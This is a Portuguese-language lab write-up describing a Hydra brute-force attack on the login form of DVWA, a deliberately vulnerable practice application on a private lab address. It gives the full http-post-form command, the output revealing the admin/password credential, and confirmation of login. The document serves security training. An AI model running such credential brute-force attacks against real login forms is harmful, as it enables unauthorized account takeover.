# 3. Cenário 2: Automação em Formulário Web (DVWA) com Hydra

## Ferramenta Escolhida
Para o ataque automatizado contra o formulário web de login do **DVWA** (`http://192.168.56.101/dvwa/login.php`), optou-se pelo **Hydra** (`v9.7`), que oferece suporte mais estável e direto para requisições `HTTP/HTTPS` via módulo `http-post-form`.

## Execução do Ataque
Utilizando as mesmas wordlists `users.txt` e `pass.txt`, os parâmetros do formulário (`username`, `password`, `Login=Login`) e a string de erro (`Login failed`) foram passados ao Hydra com a flag `-f` (parar ao encontrar a primeira credencial válida):

```bash
hydra -L users.txt -P pass.txt 192.168.56.101 http-post-form "/dvwa/login.php:username=^USER^&password=^PASS^&Login=Login:F=Login failed" -f
```

### Resultado Obtido
```text
[80][http-post-form] host: 192.168.56.101   login: admin   password: password
1 of 1 target successfully completed, 1 valid password found
```

![Ataque ao DVWA com Hydra](../images/03-hydra-dvwa.jpg)

## Validação do Acesso
A credencial encontrada (`admin` / `password`) foi utilizada no navegador em `http://192.168.56.101/dvwa/login.php`, confirmando o acesso autenticado à página inicial (`You have logged in as 'admin'`).

![Validação de acesso no DVWA](../images/04-dvwa-validacao.jpg)
